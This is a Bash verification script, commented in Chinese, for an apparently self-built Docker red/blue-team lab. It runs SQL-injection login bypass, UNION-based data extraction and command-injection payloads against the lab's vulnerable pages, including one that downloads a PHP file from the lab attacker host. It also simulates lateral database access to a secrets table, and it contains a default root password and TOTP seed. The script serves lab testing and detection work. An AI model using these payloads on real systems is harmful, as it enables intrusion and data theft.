#!/bin/bash
# 一键验收：把项目里能复现的检查全跑一遍，输出通过 / 失败
# 用法：bash /root/lab/scripts/verify-all.sh

PASS=0
FAIL=0
ok() { echo "  [通过] $1"; PASS=$((PASS+1)); }
no() { echo "  [失败] $1"; FAIL=$((FAIL+1)); }
# check 说明 实际值 期望值
check() { if [ "$2" = "$3" ]; then ok "$1：$2"; else no "$1：实际 $2，期望 $3"; fi }

echo "========== 1. 七台容器都在跑 =========="
for c in lab-attacker lab-web lab-app lab-files lab-db lab-log lab-dbaudit; do
  st=$(docker inspect -f '{{.State.Status}}' $c 2>/dev/null)
  check "$c" "$st" "running"
done

echo
echo "========== 2. 网络隔离 =========="
r=$(docker exec lab-attacker sh -c 'nc -z -w 2 10.10.20.50 3306 >/dev/null 2>&1 && echo 可连 || echo 不可连')
check "攻击机直连内网数据库 10.10.20.50:3306" "$r" "不可连"
r=$(docker exec lab-attacker sh -c 'nc -z -w 2 10.10.20.40 80 >/dev/null 2>&1 && echo 可连 || echo 不可连')
check "攻击机直连文件服务器 10.10.20.40:80" "$r" "不可连"

echo
echo "========== 3. 页面可访问 / 登录控制 =========="
code() { docker exec lab-web curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.1$1"; }
check "/index.php" "$(code /index.php)" "200"
check "/login.php（漏洞版）" "$(code /login.php)" "200"
check "/login.fixed.php（修复版）" "$(code /login.fixed.php)" "200"
check "/tools.php 未登录跳转" "$(code /tools.php)" "302"
check "/search.php 未登录跳转" "$(code /search.php)" "302"

echo
echo "========== 4. 漏洞仍然可复现（红队）=========="
T=http://10.10.10.20
curl -s -c /tmp/v.jar -o /dev/null --data-urlencode "username=admin' -- " -d "password=x" $T/login.php
who=$(curl -s -b /tmp/v.jar $T/index.php | grep -o '已登录：<strong>[^<]*' | sed 's/.*<strong>//')
check "登录页注入绕过（admin' -- ）" "$who" "admin"
rows=$(curl -s -b /tmp/v.jar -G --data-urlencode 'q=%' $T/search.php | grep -c '<td>')
if [ "$rows" -gt 0 ]; then ok "订单查询 % 通配符匹配到 $rows 个单元格"; else no "订单查询 % 通配符没匹配到数据"; fi
F1=%E5%91%98%E5%B7%A5%E8%96%AA%E9%85%AC%E8%A1%A8.csv
r=$(docker exec lab-web curl -s -o /dev/null -w '%{http_code}' "http://10.10.20.40/$F1")
check "漏洞版文件服务器：不登录直接读机密文件" "$r" "200"
rce=$(curl -s -b /tmp/v.jar -G --data-urlencode 'host=127.0.0.1; id' $T/tools.php | grep -c 'uid=33(www-data)')
if [ "$rce" -gt 0 ]; then ok "网络诊断命令注入拿到 www-data 身份"; else no "网络诊断命令注入没生效"; fi

echo
echo "========== 5. 修复版挡得住（蓝队）=========="
# 清空登录尝试表，避免上一轮留下的失败记录影响限速判断
docker exec lab-db mysql -uroot -p"${DB_ROOT_PASSWORD:-labroot}" -e 'TRUNCATE TABLE corp.login_attempts;' 2>/dev/null
# 取一次性表单参数：csrf + 验证码答案（修复版登录页现在有验证码）
form() {
  h=$(curl -s -c "$1" -b "$1" $T/login.fixed.php)
  t=$(printf '%s' "$h" | grep -o 'name="csrf" value="[^"]*"' | sed 's/.*value="//; s/"$//')
  q=$(printf '%s' "$h" | grep -o '验证码：[0-9]* + [0-9]*' | sed 's/验证码：//')
  a=$(printf '%s' "$q" | awk '{print $1 + $3}')
  printf 'csrf=%s&captcha=%s' "$t" "$a"
}
P=$(form /tmp/f.jar)
msg=$(curl -s -b /tmp/f.jar --data "$P" --data-urlencode "username=admin' -- " -d 'password=x' $T/login.fixed.php | grep -c '用户名或密码错误')
if [ "$msg" -gt 0 ]; then ok "修复版登录页挡住注入绕过"; else no "修复版登录页没挡住注入"; fi
r=$(docker exec lab-web curl -s -o /dev/null -w '%{http_code}' -d 'username=admin' -d 'password=admin123' http://127.0.0.1/login.fixed.php)
check "修复版登录页拒绝无令牌 POST" "$r" "400"
r=$(curl -s -b /tmp/f.jar -d "csrf=$(printf '%s' "$P" | sed 's/.*csrf=//; s/&.*//')&captcha=999" -d 'username=admin' -d 'password=admin123' $T/login.fixed.php | grep -c '验证码不对')
if [ "$r" -gt 0 ]; then ok "修复版登录页校验验证码"; else no "验证码没生效"; fi
# 两步验证：admin 只输密码应该停在 /mfa.php，不能直接进首页
P=$(form /tmp/f2.jar)
step1=$(curl -s -b /tmp/f2.jar -c /tmp/f2.jar -o /dev/null -w '%{http_code} %{redirect_url}' -d "$P" -d "username=admin" -d "password=admin123" $T/login.fixed.php)
if [ "$(printf '%s' "$step1" | grep -c 'mfa.php')" -gt 0 ]; then ok "两步验证：只输密码停在动态码页"; else no "两步验证没生效（$step1）"; fi
r=$(curl -s -b /tmp/f2.jar -c /tmp/f2.jar -d 'code=000000' $T/mfa.php | grep -c '动态码不对')
if [ "$r" -gt 0 ]; then ok "两步验证：错误动态码被拒"; else no "错误动态码没有被拒"; fi
code6=$(python3 /root/lab/scripts/totp-code.py JBSWY3DPEHPK3PXP)
r=$(curl -s -b /tmp/f2.jar -c /tmp/f2.jar -o /dev/null -w '%{http_code}' -d "code=$code6" $T/mfa.php)
check "两步验证：正确动态码建立登录态" "$r" "302"
blocked=$(curl -s -b /tmp/f2.jar -G --data-urlencode 'host=127.0.0.1; id' $T/tools.fixed.php | grep -c '只支持域名或 IP')
if [ "$blocked" -gt 0 ]; then ok "修复版网络诊断挡住命令注入"; else no "修复版网络诊断没挡住"; fi
# 按 IP 限速：换用户名继续试，应该被整段挡住（这条会留下失败记录，放最后）
ipblocked=0
i=1
while [ $i -le 20 ]; do
  P=$(form /tmp/f3.jar)
  body=$(curl -s -b /tmp/f3.jar -c /tmp/f3.jar -d "$P" -d "username=u$i" -d "password=x$i" $T/login.fixed.php)
  if [ "$(printf '%s' "$body" | grep -c 'IP 失败次数过多')" -gt 0 ]; then ipblocked=1; break; fi
  i=$((i+1))
done
if [ "$ipblocked" = "1" ]; then ok "换用户名继续试会被 IP 限速挡住"; else no "IP 限速没生效"; fi
r=$(docker exec lab-web curl -s -o /dev/null -w '%{http_code}' "http://10.10.20.41/$F1")
check "修复版文件服务器：不带认证" "$r" "401"
r=$(docker exec lab-web curl -s -u labuser:labpass123 -o /dev/null -w '%{http_code}' "http://10.10.20.41/$F1")
check "修复版文件服务器：带正确账号" "$r" "200"

echo
echo "========== 6. 日志集中化 =========="
r=$(docker exec lab-log sh -c "grep -c 'web\[' /var/log/central.log")
if [ "$r" -gt 0 ]; then ok "日志中心收到 web 访问日志 $r 行"; else no "日志中心没有 web 日志"; fi
r=$(docker exec lab-log sh -c "grep -c 'files\[' /var/log/central.log")
if [ "$r" -gt 0 ]; then ok "日志中心收到 files 访问日志 $r 行"; else no "日志中心没有 files 日志"; fi
r=$(docker exec lab-log sh -c "grep -c 'dbaudit\[' /var/log/central.log")
if [ "$r" -gt 0 ]; then ok "日志中心收到 db 审计日志 $r 行"; else no "日志中心没有 db 审计日志"; fi
r=$(docker exec lab-db mysql -uroot -p"${DB_ROOT_PASSWORD:-labroot}" -N -B -e 'SELECT CONCAT(@@log_output,"/",@@general_log);' 2>/dev/null)
check "数据库查询日志配置（log_output/general_log）" "$r" "TABLE/1"
r=$(docker exec lab-log sh -c 'wc -l < /var/log/central.log')
if [ -s /root/lab/log/data/central.log ]; then ok "central.log 已落盘宿主机（$r 行）"; else no "central.log 没有落盘"; fi

echo
echo "========== 6.5 制造测试流量（让检测规则有据可查，不依赖历史日志）=========="
T=http://10.10.10.20
curl -s -c /tmp/gen.jar -o /dev/null --data-urlencode "username=admin' -- " -d 'password=x' $T/login.php 2>/dev/null
curl -s -b /tmp/gen.jar -o /dev/null -G --data-urlencode "q=' UNION SELECT 1,1,note,0 FROM secrets -- " $T/search.php 2>/dev/null
curl -s -b /tmp/gen.jar -o /dev/null -G --data-urlencode 'host=127.0.0.1; id' $T/tools.php 2>/dev/null
curl -s -b /tmp/gen.jar -o /dev/null -G --data-urlencode 'host=127.0.0.1; curl -s http://10.10.10.10:8000/x.php -o /tmp/x.php' $T/tools.php 2>/dev/null
docker exec lab-web curl -s -o /dev/null 'http://10.10.20.40/%E5%91%98%E5%B7%A5%E8%96%AA%E9%85%AC%E8%A1%A8.csv' 2>/dev/null
# 再从 web 连一次数据库（模拟横向），让审计日志有"远程连接 + 敏感查询"
docker exec -i lab-web php <<'PHP' 2>/dev/null
<?php
$pass = getenv('DB_ROOT_PASSWORD') ?: 'labroot';
$pdo = new PDO('mysql:host=10.10.20.50;port=3306;charset=utf8mb4', 'root', $pass, [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
]);
$pdo->query('SELECT id, note FROM corp.secrets')->fetchAll();
$pdo->query('SELECT user, host FROM mysql.user')->fetchAll();
$pdo->query('SHOW GRANTS')->fetchAll();
PHP
sleep 12   # 等数据库审计采集器（5 秒一轮）把新记录送到日志中心
ok "测试流量已生成（登录绕过、UNION、命令注入、落地脚本、文件下载、连库取密）"

echo
echo "========== 7. 检测规则命中 =========="
OUT=$(bash /root/lab/scripts/step4-detect.sh)
for rule in R1 R9 R13 R14 R15 R16; do
  n=$(echo "$OUT" | tr -d '\r' | awk -v r="$rule" '$0 ~ "----- "r" " {found=1} found && /命中行数/ {gsub(/[^0-9]/,""); print; exit}')
  if [ -n "$n" ] && [ "$n" -gt 0 ]; then ok "$rule 命中 $n 条"; else no "$rule 没有命中"; fi
done

echo
echo "========== 8. 检测工程化 =========="
bash /root/lab/scripts/fim-check.sh >/dev/null 2>&1
check "文件完整性检查（web 站点目录 + db 文件目录）" "$?" "0"
n=$(ls /root/lab/detection/sigma/*.yml 2>/dev/null | wc -l | tr -d ' ')
check "Sigma 规则文件数量" "$n" "7"
if python3 -c "import yaml,glob; [yaml.safe_load(open(f, encoding='utf-8')) for f in glob.glob('/root/lab/detection/sigma/*.yml')]" 2>/dev/null; then
  ok "Sigma 规则全部能解析（pyyaml 校验通过）"
else
  no "Sigma 规则解析失败"
fi
n=$(ALERT_DRY=1 bash /root/lab/scripts/alert.sh 2>/dev/null | grep -c '"hits"')
if [ "$n" -gt 0 ]; then ok "告警 dry 模式可用（聚合/抑制依赖它）"; else no "告警 dry 模式异常"; fi
bash /root/lab/scripts/publish-check.sh >/dev/null 2>&1
if [ "$?" -eq 0 ]; then ok "发布检查：敏感文件都被 .gitignore 挡住"; else no "发布检查：有敏感文件漏网"; fi
sigma_line=$(python3 /root/lab/scripts/sigma-check.py 2>/dev/null | tail -1)
sigma_fired=$(printf '%s' "$sigma_line" | sed 's/.*规则，\([0-9]*\) 条.*/\1/')
check "Sigma 规则在真实日志上命中条数" "$sigma_fired" "7"
bash /root/lab/scripts/static-check.sh >/dev/null 2>&1
if [ "$?" -eq 0 ]; then ok "静态检查：PHP / Shell / Python 语法全部通过"; else no "静态检查：有语法错误"; fi
python3 /root/lab/tests/test_sigma.py >/dev/null 2>&1
if [ "$?" -eq 0 ]; then ok "检测规则回归测试：7 条规则全部通过"; else no "检测规则回归测试失败"; fi
python3 /root/lab/scripts/net-baseline.py >/dev/null 2>&1
if [ "$?" -eq 0 ]; then ok "网络连接基线：没有越权连接"; else no "网络连接基线：发现越权连接"; fi
python3 /root/lab/scripts/report.py >/dev/null 2>&1
rep=$(ls -t /root/lab/docs/reports/*.md 2>/dev/null | head -1)
rows=$(grep -c '^| 2026' "$rep" 2>/dev/null || echo 0)
if [ "${rows:-0}" -gt 0 ]; then ok "事件时间线报告可自动生成（$rows 行）"; else no "事件时间线报告生成失败"; fi

echo
echo "========== 9. 文档自检 =========="
# 期望项数 = 当前通过 + 失败 + 这一项自己
bash /root/lab/scripts/doc-check.sh $((PASS + FAIL + 1)) >/dev/null 2>&1
if [ "$?" -eq 0 ]; then ok "文档自检：项数一致、引用文件都存在"; else no "文档自检失败（单独跑 scripts/doc-check.sh 看细节）"; fi

echo
echo "=========================================="
echo "通过 $PASS 项，失败 $FAIL 项"
if [ "$FAIL" -eq 0 ]; then echo "结论：全部通过"; else echo "结论：有 $FAIL 项失败，看上面 [失败] 那几行"; fi
